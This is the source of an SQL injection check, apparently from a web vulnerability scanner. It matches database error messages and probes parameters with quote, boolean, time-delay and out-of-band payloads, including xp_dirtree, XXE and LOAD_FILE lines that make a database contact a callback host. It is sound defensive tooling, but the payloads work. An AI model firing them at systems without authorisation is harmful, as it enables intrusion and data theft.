// SQL injection (CWE-89): errors that an escaped quote cures, expressions that keep the value,
// boolean differences, time delays and out-of-band lookups ({{oast:sqli-oob}}, filed when the hit arrives).

fn sql_errors() {
    [
        "You have an error in your SQL syntax", "SQL syntax.*MySQL", "Warning.*mysqli?_",
        "MySqlClient\\.", "PostgreSQL.*ERROR", "Warning.*\\Wpg_", "Npgsql\\.",
        "syntax error at or near", "unterminated quoted string", "ORA-[0-9]{5}",
        "quoted string not properly terminated", "SQLite/JDBCDriver", "SQLite\\.Exception",
        "SQLITE_ERROR", "sqlite3\\.OperationalError", "Unclosed quotation mark after the character string",
        "Microsoft SQL Native Client error", "\\[SQL Server\\]", "ODBC SQL Server Driver",
        "SQLSTATE\\[", "Incorrect syntax near", "DB2 SQL error", "SQLCODE=-?[0-9]+",
        "org\\.hsqldb\\.jdbc", "org\\.h2\\.jdbc", "Sybase message", "com\\.mysql\\.jdbc",
        "org\\.postgresql\\.util\\.PSQLException", "Microsoft OLE DB Provider for SQL Server",
        "near \".+\": syntax error"
    ]
}

fn sql_error(body) {
    for re in sql_errors() {
        let m = regex_find(re, body);
        if m != () {
            return m;
        }
    }
    ""
}

fn remediation() {
    "Use parameterized queries (prepared statements) for every value that reaches SQL; never build queries by string concatenation. Apply least privilege to the database account."
}

// The functions with `this` take one parameter under test: #{x, base, p, wrong}, with the exchange
// id, the answer to the unchanged request and the insertion point.

// The probe of `payload` after the value: #{page, r, error}, with `page` as `sqli_verdict` takes
// it and `error` the database error it shows ("" when none, or when the page shows one anyway).
fn read(payload) {
    let base = this.base;
    let p = this.p;
    let written = p.value + payload;
    let r = scan.probe(this.x, p.id, written);
    let error = if sql_error(base.body) == "" { sql_error(r.body) } else { "" };
    let page = if r.status == 429 && base.status != 429 {
        // A rate limit says nothing about the payload.
        "lost"
    } else if kg_block_page(r, base) {
        "blocked"
    } else if error != "" {
        "db_error"
    } else if kg_block_status(r, base) {
        if this.refuses(r, written) { "other" } else { "blocked" }
    } else if r.status >= 500 && base.status < 500 {
        "error"
    } else if kg_same(base, r, written, p.value) {
        "same"
    } else {
        "other"
    };
    #{page: page, r: r, error: error}
}

// Whether the application itself refuses with the page `r`, the answer to `written`: a wrong but
// harmless value gets it too. Sends that value once per parameter.
fn refuses(r, written) {
    let p = this.p;
    if this.wrong == () {
        let value = p.value + if regex_is_match("^-?[0-9]+$", p.value) { "" + kg_rand(10000, 60000) } else { kg_token() };
        this.wrong = #{value: value, r: scan.probe(this.x, p.id, value)};
    }
    let wrong = this.wrong;
    r.status == wrong.r.status
        && (kg_similar(wrong.r, r) >= 0.95 || kg_plain(r.body, written, p.value) == kg_plain(wrong.r.body, wrong.value, p.value))
}

// The verdict on two payloads sent in the order `sent`, whose answers `trial` holds as
// [broken, mended]. Unless that settles it, sends them again, and once more when the second time
// agrees. The repeats go in the reverse order, so a fault on every n-th request does not pass.
fn settle(kind, trial, sent) {
    let trials = [trial];
    let verdict = sqli_verdict(kind, trials);
    if verdict != "inconclusive" {
        return verdict;
    }
    for repeat in 0..2 {
        let second = this.read(sent[1]).page;
        let first = this.read(sent[0]).page;
        trials.push(if kind == "quote" { [first, second] } else { [second, first] });
        verdict = sqli_verdict(kind, trials);
        if verdict != "confirmed" && verdict != "likely" { break; }
    }
    verdict
}

// `[title, broken, mended]`: the mended payload keeps the value, the broken one does not.
fn value_pairs(p, quote_matters) {
    let pairs = [];
    if quote_matters {
        if regex_is_match("^-?[0-9]{1,18}$", p.value) {
            pairs.push(["arithmetic", "-", "-0"]);
        }
        for join in kg_take(["'||'", "' '", "'+'"]) {
            pairs.push(["string concatenation", "'", join]);
        }
    }
    pairs + kg_take([["boolean-based", "' AND '1'='2", "' AND '1'='1"], ["boolean-based", " AND 1=2", " AND 1=1"]])
}

fn check(ex) {
    let found = [];
    let base = scan.probe(ex.id);
    for p in kg_points(ex, 30) {
        let test = #{x: ex.id, base: base, p: p, wrong: ()};
        let hit = false;
        // Filed unless a delay proves more.
        let weak = ();
        // An application that ignores a quote keeps the value out of SQL strings and numbers.
        let quote_matters = false;
        for pair in kg_take([["'", "''"], ["\"", "\"\""], ["')", "'')"], ["\\", "\\\\"]]) {
            let q = pair[0];
            let a = test.read(q);
            if q == "'" {
                quote_matters = a.page != "same" && a.page != "blocked";
            }
            // Other characters than ' break JSON or scripts too: only a database error counts.
            if a.page != "db_error" && !(q == "'" && a.page == "error") {
                continue;
            }
            let trial = [a.page, test.read(pair[1]).page];
            let verdict = test.settle("quote", trial, pair);
            if verdict == "confirmed" {
                found.push(kg_issue("sqli-error", "SQL injection (error-based)", "high", "firm", p, a.r,
                    "payload " + q + " → " + kg_around(a.r.body, a.error) + "; " + pair[1] + " → no error (three times)",
                    "Appending " + q + " to the value made the response show a database error and the escaped " + pair[1] + " did not, so the value reaches an SQL query unescaped.",
                    "89", remediation()));
                hit = true;
                break;
            }
            if a.error != "" {
                found.push(kg_issue("sqli-error", "SQL injection (error-based)", "high", "tentative", p, a.r,
                    "payload " + q + " → " + kg_around(a.r.body, a.error),
                    "Appending " + q + " to the value made the response show a database error, but the escaped " + pair[1] + " did not settle whether the value causes it: it may stand outside quotes, or the database only failed to convert it.",
                    "89", remediation()));
                hit = true;
                break;
            }
            if verdict == "likely" {
                weak = kg_issue("sqli-error", "SQL injection (error-based)", "high", "tentative", p, a.r,
                    "payload " + q + " → status " + a.r.status + "; " + pair[1] + " → no error (three times)",
                    "Appending " + q + " to the value made the request fail and the escaped " + pair[1] + " did not, so the value reaches a parser that pairs quotes. No database error shows that it is SQL.",
                    "89", remediation());
                break;
            }
        }
        if hit { continue; }
        for pair in if weak == () { value_pairs(p, quote_matters) } else { [] } {
            let kept = test.read(pair[2]);
            if kept.page != "same" { continue; }
            let changed = test.read(pair[1]);
            if test.settle("value", [changed.page, kept.page], [pair[2], pair[1]]) == "likely" {
                found.push(kg_issue("sqli-boolean", "SQL injection (" + pair[0] + ")", "high", "tentative", p, changed.r,
                    "payload " + pair[2] + " → the original page (status " + kept.r.status + "); " + pair[1] + " → another page (status " + changed.r.status + "), three times",
                    "An SQL expression that keeps the value left the response unchanged while one that does not changed it.",
                    "89", remediation()));
                hit = true;
                break;
            }
        }
        if hit { continue; }
        let late = kg_delay_confirm(ex, p, ["' AND SLEEP({s})-- -", "'; WAITFOR DELAY '0:0:{s}'-- -", "'||pg_sleep({s})-- -", " AND SLEEP({s})", "1; SELECT pg_sleep({s})", "'||DBMS_PIPE.RECEIVE_MESSAGE('kg',{s})||'", "' AND 1=(SELECT 1 FROM PG_SLEEP({s}))-- -"], base);
        if late != () {
            found.push(kg_issue("sqli-time", "SQL injection (time-based)", "high", "firm", p, late.r, late.evidence,
                "A database sleep function in the value ran as SQL: the response waited as long as the function asked for.",
                "89", remediation()));
            continue;
        }
        if weak != () {
            found.push(weak);
        }
        // Out-of-band: the database resolves a fresh OAST domain (filed when the hit arrives).
        if kg_strength() != "low" {
            for q in [
                "';EXEC master..xp_dirtree '//{{oast:sqli-oob}}/a'-- -",
                "'||(SELECT EXTRACTVALUE(xmltype('<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY % k SYSTEM \"http://{{oast:sqli-oob}}/\">%k;]>'),'/l') FROM dual)||'",
                "' AND LOAD_FILE(CONCAT('\\\\\\\\','{{oast:sqli-oob}}','\\\\a'))-- -"
            ] {
                kg_blind(ex.id, p.id, p.value + q, #{});
            }
        }
    }
    found
}
